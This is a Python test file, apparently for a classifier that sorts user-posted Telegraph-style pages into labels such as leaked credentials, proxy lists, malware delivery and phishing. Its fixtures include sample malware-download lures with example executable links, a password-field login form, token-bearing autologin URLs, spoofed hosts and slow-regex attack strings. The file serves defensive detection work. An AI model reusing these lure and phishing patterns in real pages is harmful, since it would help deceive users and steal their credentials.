def test_a_rule_that_decides_alone_gives_the_page_its_label(rule, label, body):
    hits = classify("Accounts", body)
    assert rule in fired(hits)
    assert primary_label(labels_for(category_scores(hits))) == label


@pytest.mark.parametrize(
    "check, href, expected",
    [
        (is_page_link, "/Some-Title-10-12", True),
        (is_page_link, "/Some-Title-10-12-1497", True),
        (is_page_link, "/Заголовок-01-31-7", True),
        (is_page_link, "/Some-Title-13-12", False),  # no thirteenth month
        (is_page_link, "/Some-Title-10-32", False),
        (is_page_link, "/Some-Title-10-12-12345678", False),  # the counter has seven digits at most
        (is_page_link, "/Some-Title-10-12-1234567", True),
        (is_page_link, "/Some-Title-00-12", False),  # and no month or day 00
        (is_page_link, "/Some-Title-10-00", False),
        (is_page_link, "/Some#Title-10-12", False),  # a fragment or a space ends a path
        (is_page_link, "/Some Title-10-12", False),
        (is_page_link, "/Some-Title", False),
        (is_page_link, "/file/abc-10-12", False),  # a path of two parts
        (is_page_link, "/Some-Title-10-12?x=1", False),
        (is_page_link, "Some-Title-10-12", False),
        (is_page_link, "//example.com/Some-Title-10-12", False),
        (is_page_link, "/" + "a" * 300 + "-10-12", True),
        (is_page_link, "/" + "a" * 301 + "-10-12", False),
        (is_telegraph_link, "/Some-Title-10-12", True),
        (is_telegraph_link, "https://telegra.ph/Some-Title-10-12", True),
        (is_telegraph_link, "http://www.telegra.ph/Some-Title-10-12-3/", True),
        (is_telegraph_link, "HTTPS://Telegra.ph/Some-Title-10-12", True),
        (is_telegraph_link, "https://telegra.ph/", False),
        (is_telegraph_link, "https://telegra.ph/file/abc.jpg", False),
        (is_telegraph_link, "https://telegra.ph.example.com/Some-Title-10-12", False),
        (is_telegraph_link, "https://example.com/Some-Title-10-12", False),
        (is_telegraph_link, "https://telegra.ph/" + "a" * 320, False),
        # 340 characters are read and 341 are not, whatever they are
        (is_telegraph_link, "https://telegra.ph/Some-Title-10-12" + "/" * 305, True),
        (is_telegraph_link, "https://telegra.ph/Some-Title-10-12" + "/" * 306, False),
        # the site alone, whatever the link names there
        (goes_to_telegraph, "https://telegra.ph/file/abc.jpg", True),
        (goes_to_telegraph, "http://WWW.Telegra.ph/", True),
        (goes_to_telegraph, "https://telegra.ph.example.com/", False),
        (goes_to_telegraph, "https://example-telegra.ph/", False),
        (goes_to_telegraph, "/Some-Title-10-12", False),  # no scheme, so no site
        (is_telegram_link, "https://t.me/somenews", True),
        (is_telegram_link, "http://T.me/+AbCdEfGhIjKlMnOp", True),
        (is_telegram_link, "t.me/somenews", True),
        (is_telegram_link, "//t.me/somenews", True),
        (is_telegram_link, "https://www.t.me/somenews", True),
        (is_telegram_link, "https://www.telegram.me/somenews", True),
        (is_telegram_link, "https://telegram.me/somenews", True),
        (is_telegram_link, "https://telegram.dog/somenews", True),
        (is_telegram_link, "https://somenews.t.me", True),
        (is_telegram_link, "https://t.me?start=1", True),
        (is_telegram_link, "https://t.me#somenews", True),
        # a browser reads a backslash as a slash: it ends the host
        (is_telegram_link, "https://t.me\\somenews", True),
        (is_telegram_link, "https://shop.example.com\\.t.me/", False),
        (is_telegram_link, "tg://resolve?domain=somenews", True),
        (is_telegram_link, " https://t.me/somenews\n", True),
        (is_telegram_link, "https://t.me.example.com/somenews", False),
        (is_telegram_link, "https://nott.me/somenews", False),
        (is_telegram_link, "https://example.com/t.me/somenews", False),
        (is_telegram_link, "https://example.com/?next=https://t.me/somenews", False),
        # where a browser goes is the host after the @
        (is_telegram_link, "https://t.me@example.com/somenews", False),
        (is_telegram_link, "ftp://t.me/somenews", False),
        # The plan's words: anything else that holds :// is not Telegram. A
        # share link written without its own scheme is turned away with them
        (is_telegram_link, "t.me/share/url?url=https://example.com/", False),
        (is_telegram_link, "/t.me/somenews", False),
        (is_telegram_link, "https://telegram.org/", False),  # the company's site is not a channel
        (is_telegram_link, "", False),
    ],
)
def test_a_link_is_judged_by_where_it_goes(check, href, expected):
    assert check(href) is expected


@pytest.mark.parametrize(
    "rule, body",
    [
        ("combo_lines", "\n".join(COMBO_LINES[:2])),
        ("some_secrets", "\n".join(PASSWORD_LINES[:2])),
        ("many_secrets", "\n".join(PASSWORD_LINES[:9])),
        ("ip_port_list", "8.8.8.8:1080\n1.1.1.1:3128"),
        ("proxy_config_keys", '{"port": 443}'),
        ("price_list", "\n".join(PRICE_LINES[:9])),
        ("drainer_terms_repeated", "Airdrop today\nand an airdrop tomorrow"),
    ],
)
def test_a_rule_that_counts_needs_its_whole_count_in_the_body(rule, body):
    # The description repeats the first lines of the body. A rule that read
    # the text and not the body would count each of them twice.
    assert rule not in fired(classify("Accounts", body, description=body))


def test_secrets_behind_a_bare_word_and_colon_are_not_counted():
    # The movie-link shape: redaction hashed the value of Size:400MB.
    body = "\n".join(f"Size:{SECRET} Quality:{OTHER_SECRET}" for _ in range(8))
    hits = classify("Movie 2026", body)
    assert not {"many_secrets", "some_secrets"} & fired(hits)


def test_secrets_behind_a_password_label_and_colon_are_counted():
    body = "\n".join(f"panel{n} Password:{SECRET} db_pass:{OTHER_SECRET}" for n in range(5))
    assert "many_secrets" in fired(classify("logins", body))


def test_email_password_lines_are_left_to_combo_lines():
    hits = classify("Accounts", "\n".join(COMBO_LINES))
    assert "combo_lines" in fired(hits)
    assert "many_secrets" not in fired(hits)


@pytest.mark.parametrize(
    "url, logs_in",
    [
        (f"https://m.dating.example.com/autologin/?key={SECRET}", True),
        ("https://dating.example.com/Token-Login/7", True),
        # The names redact.py hashes a value behind, in a query or a fragment
        (f"https://d.example.com/in?token={SECRET}", True),
        (f"https://d.example.com/in?u=7&auth={SECRET}", True),
        (f"https://d.example.com/#access_token={SECRET}", True),
        (f"https://d.example.com/in?login_token={SECRET}", True),
        (f"https://d.example.com/in?session={SECRET}", True),
        (f"https://d.example.com/in?sid={SECRET}", True),
        (f"https://d.example.com/in?code={SECRET}", True),
        # Hashed for another reason, a card number say, and not a login parameter
        (f"https://shop.example.com/item?barcode={SECRET}", False),
        ("https://d.example.com/in?token=see-the-docs", False),
    ],
)
def test_an_autologin_link_has_the_word_or_a_hashed_login_parameter(url, logs_in):
    assert is_autologin_link(url) is logs_in


# --------------------------------------------------------------------------
# proxy_list
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "body",
    [
        f"vless://{SECRET}@vpn.example.org:443?security=tls#home",
        f"vmess://{SECRET}@vpn.example.org:443",
        f"ss://{SECRET}@vpn.example.org:8388",
        f"trojan://{SECRET}@vpn.example.org:443",
        "socks5://8.8.8.8:1080",
        "8.8.8.8:1080\n1.1.1.1:3128\n9.9.9.9:8080",
        f"https://t.me/proxy?server=8.8.8.8&port=443&secret={SECRET}",
        f"tg://proxy?server=p.example.org&port=443&secret={SECRET}",
        "https://t.me/socks?server=p.example.org&port=1080",
    ],
)
def test_proxy_endpoints_are_a_proxy_list(body):
    assert "proxy_list" in labels("free proxy", "fresh today:\n" + body)


def test_private_ip_ports_are_not_a_proxy_list():
    body = "192.168.1.1:8080\n10.0.0.1:3128\n127.0.0.1:9050"
    hits = classify("notes", body)
    assert not {"ip_port_list", "single_ip_port"} & fired(hits)


@pytest.mark.parametrize(
    "link",
    [
        f"vless://{SECRET}@vpn.example.org:443?security=tls",
        f"https://t.me/proxy?server=p.example.org&port=443&secret={SECRET}",
    ],
)
def test_a_long_proxy_list_is_not_leaked_credentials(link):
    # Each link's user id or secret is hashed, but it is a proxy and not an account.
    found = labels("free vpn", "\n".join(f"{link}#{n}" for n in range(12)))
    assert primary_label(found) == "proxy_list"
    assert "leaked_credentials" not in found


# --------------------------------------------------------------------------
# malware_delivery
# --------------------------------------------------------------------------


@pytest.mark.parametrize("extension", ["exe", "apk", "msi", "scr", "ps1", "lnk", "hta", "iso"])
def test_a_link_to_an_executable_is_malware_delivery(extension):
    body = f"download https://files.example.com/setup.{extension} and run it"
    assert "malware_delivery" in labels("Update", body)


@pytest.mark.parametrize("extension", ["zip", "rar", "7z"])
def test_a_link_to_an_archive_is_an_archive_link(extension):
    assert is_archive_link(f"https://files.example.com/book.{extension}") is True


@pytest.mark.parametrize(
    "link",
    [
        "http://files.example.com/setup.exe",
        "https://files.example.com/setup.EXE?dl=1",
        "https://files.example.com/a/b/tool.msi#frag",
        "(https://files.example.com/setup.exe).",
        "https://files.example.com/setup.exe, then run it",
        '<a href="https://files.example.com/setup.exe">here</a>',
        "<https://files.example.com/setup.exe>",
    ],
)
def test_a_url_whose_path_ends_in_the_extension_is_a_file_link(link):
    assert "executable_link" in fired(classify("Update", f"get {link}"))


def test_two_file_links_are_two_matches():
    body = "https://a.example.com/x.exe and https://b.example.com/y.apk and https://c.example.com/page"
    hit = next(h for h in classify("Update", body) if h.rule.name == "executable_link")
    assert (hit.evidence, hit.matches) == ("https://a.example.com/x.exe", 2)


@pytest.mark.parametrize(
    "body",
    [
        "new laptop review https://www.msi.com/Laptop/Example-15 is out",
        "docs https://docs.example.com/a.zip.html and https://my.rar.example.org/",
        "https://example.com/setup.exe/readme",
        "http://[broken/setup.exe",
    ],
)
def test_an_extension_in_the_hostname_or_mid_path_is_not_a_file_link(body):
    hits = classify("review", body)
    assert not {"executable_link", "archive_link"} & fired(hits)
    assert "malware_delivery" not in labels_for(category_scores(hits))


def test_the_rules_about_links_read_the_targets_behind_the_link_text():
    # Decided 22 November: the address behind "Download here" is not in the text.
    links = [
        "https://abc123.trycloudflare.com/gate",
        "https://pastebin.com/raw/Ab12Cd34",
        f"https://dating.example.com/in?token={SECRET}",
        f"https://dating.example.com/l/{SECRET}/open",
        f"vless://{SECRET}@vpn.example.org:443",
        "tg://proxy?server=p.example.org&port=443",
        "https://files.example.com/setup.exe",
        "https://files.example.com/book.zip",
        "https://mega.nz/file/abc",
        "https://files.example.com/s/1abc?pwd=x1y2",
        f"http://{ONION_V3}/",
        "https://login-check.pages.dev/",
        "https://bit.ly/3abcde",
        "https://t.me/+AbCdEfGhIjKlMnOp",
        "https://t.me/some_shop_bot",
        "https://teraboxapp.com/s/1abc",
    ]
    text = page_text({"title": "note", "description": "", "content": ["Download here"]})
    assert fired(classify_page("note", "", text, links=links)) >= {
        "tunnel_host",
        "raw_paste_link",
        "autologin_link",
        "token_in_path",
        "proxy_uri",
        "telegram_proxy_link",
        "executable_link",
        "archive_link",
        "file_host_link",
        "password_label",
        "onion_address",
        "free_host_link",
        "shortener_link",
        "telegram_invite",
        "telegram_bot_link",
        "movie_link_terms",
    }


# --------------------------------------------------------------------------
# phishing
# --------------------------------------------------------------------------


def test_the_source_of_a_login_form_is_phishing():
    body = '<form action="post.php"><input name="p" type="password"></form>'
    assert "phishing" in labels("PayPal", body)


@pytest.mark.parametrize(
    "tag, is_password",
    [
        ('<input name="p" type="password">', True),
        ("<input name='p' type='password'>", True),
        ("<input type=PASSWORD>", True),
        ('<input name="q" type="text">', False),
        ('<input name="password" type="text">', False),
    ],
)
def test_an_input_tag_counts_only_when_its_type_is_password(tag, is_password):
    assert ("login_form_source" in fired(classify("form", tag))) is is_password


def test_each_input_tag_of_a_form_is_read_on_its_own():
    # Found by the review: three tags on one line, two of them password fields.
    body = '<input name="user" type="text"><input name="p" type="password"><input type=PASSWORD>'
    hit = next(h for h in classify("form", body) if h.rule.name == "login_form_source")
    assert hit.matches == 2


# --------------------------------------------------------------------------
# seo_spam, placeholder and prose
# --------------------------------------------------------------------------


@pytest.mark.parametrize("host", ["mdisk.me/convertor/1x2", "teraboxapp.com/s/1abc"])
def test_a_movie_link_page_is_seo_spam(host):
    assert "seo_spam" in labels("Movie 2026", f"watch online https://{host}")


def test_an_api_test_page_is_a_placeholder_and_not_a_pointer():
    hits = classify("Hello", API_SAMPLE, API_SAMPLE)
    assert category_scores(hits)["pointer"] == 1
    assert labels_for(category_scores(hits)) == ["placeholder"]


def test_a_long_text_with_no_link_is_prose():
    assert labels("Story", FILLER * 80) == ["prose"]


# --------------------------------------------------------------------------
# primary label and pages with two labels
# --------------------------------------------------------------------------


def test_a_page_keeps_every_label_it_earns_and_the_first_in_category_order_is_primary():
    body = "\n".join(COMBO_LINES[:3]) + "\nwatch https://teraboxapp.com/s/1abc"
    found = labels("Accounts", body)
    assert found == ["leaked_credentials", "seo_spam"]
    assert primary_label(found) == "leaked_credentials"


def test_template_spam_outranks_every_category_but_resolver():
    found = labels("Accounts", "\n".join(COMBO_LINES[:3]), templated=True)
    assert {"template_spam", "leaked_credentials"} <= set(found)
    assert primary_label(found) == "template_spam"


def test_an_ordinary_page_has_no_label():
    found = labels("Meeting notes", "We met on Tuesday and agreed to meet again.")
    assert found == []
    assert primary_label(found) is None


# --------------------------------------------------------------------------
# no crafted page may take seconds (the review of 22 November)
# --------------------------------------------------------------------------

ADVERSARIAL_PAGES = {
    "tracking url then text": "https://example.com/r?d=" + "aB3-" * 15000 + "\nsee you there",
    "http:// repeated": "http://" * 9100,
    "https://a. repeated": "https://a." * 6400,
    "<input repeated": "<input" * 10600,
    "proxy link repeated": "server= " + "t.me/proxy?" * 5800,
    "t.me/ repeated": "t.me/" * 12800,
    "at signs": "@" * 64000,
    "scheme separators": "://" * 21000,
    "markers": "SECRET{" * 9100,
    "storage markers": "/!" * 32000,
    "api_hash repeated": "api_hash" * 8000,
    ".onion repeated": ".onion" * 10600,
    "quotes and colons": '":' * 32000,
    "one long line of words": "word " * 12800,
    # --- for the computed rules of 6 December: runs for the encoded-run and
    # the page-source tests, and pages whose links are the hostile part ---
    "base64 of bytes": base64.b64encode(bytes((n * 197 + 13) % 256 for n in range(48000))).decode("ascii"),
    "base64 of text": base64.b64encode(b"plain words " * 4000).decode("ascii"),
    "base64 of base64": base64.b64encode(base64.b64encode(bytes(range(256)) * 140)).decode("ascii"),
    "base85 of bytes": base64.b85encode(bytes((n * 197 + 13) % 256 for n in range(51000))).decode("ascii"),
    "base85 punctuation": "!#$%&()*" * 8000,
    "hex": "0123456789abcdef" * 4000,
    "one letter": "A" * 64000,
    "one letter then five equals signs": "A" * 63990 + "=====",
    "lines of sixty": ("A" * 60 + "\n") * 1050,
    "pieces of one": "A " * 32000,
    "short lines": "ab\n" * 21000,
    "blank lines": "\n" * 64000,
    "tags": "<a>" * 21000,
    "tags never closed": ("<" + "a" * 200) * 320,
    "angle brackets": "<" * 64000,
    "a link of 64 KB to a page": [link("/" + "a-" * 32000 + "10-12")],
    "a link of 64 KB to telegram": [link("https://t.me/" + "a/" * 32000)],
    "a link of 64 KB with a query": [link("https://example.com/?" + "a=1&" * 16000)],
    "3,000 links to 3,000 sites": [link(f"https://site{n}.example.com/{n}", "w ") for n in range(3000)],
    "1,500 links shown": [link(f"https://site{n}.example.com/{n}", f"https://site{n}.example.com/{n}\n") for n in range(1500)],
    "3,000 links to pages": page_links_to(3000),
    "3,000 links to telegram": [link(f"https://t.me/channel{n}", "w ") for n in range(3000)],
    "3,000 links with no host": [link(f"https://[{n}", "w ") for n in range(3000)],
    # --- for the pattern rules of 6 December ---
    "hashed ids in paths": ("/" + SECRET) * 880,
    "logins and hashed secrets": ("a" * 64 + ":" + SECRET + " ") * 460,
    "token keys": '"access_token"    :    "' * 2700,
    "token keys never closed": '"access_token' * 4900,
    "prices": "$1.00 " * 10600,
    "prices cut short": "$ 12345." * 8000,
    "dollar signs": "$" * 64000,
    "prices over one link 3,000 times": ["$1.00 " * 7600, *(link(SHOP_LINK, "b ") for _ in range(3000))],
    "password labels": "password: " * 6400,
    "password labels with no separator": "mot de passe   " * 4200,
    "pass repeated": "pass" * 16000,
    "passport fields": "паспорт " * 8000,
    "passport fields and thirty letters": ("паспорт" + "x" * 30) * 1700,
    "birth date fields": "дата рождения ...... " * 3000,
    "drainer words": "airdrop " * 8000,
}


@pytest.mark.parametrize("name", sorted(ADVERSARIAL_PAGES))
def test_classifying_one_crafted_page_takes_well_under_a_second(name, laptop_seconds):
    # A page is up to 64 KB and whoever posts it chooses every character. The
    # first shape took 54 seconds at 4,000 characters before 22 November, and
    # the next four about ten seconds each at this size.
    body = ADVERSARIAL_PAGES[name]
    description = body[:300] if isinstance(body, str) else ""
    assert laptop_seconds(lambda: classify("Title", body, description=description)) < 1.0, name
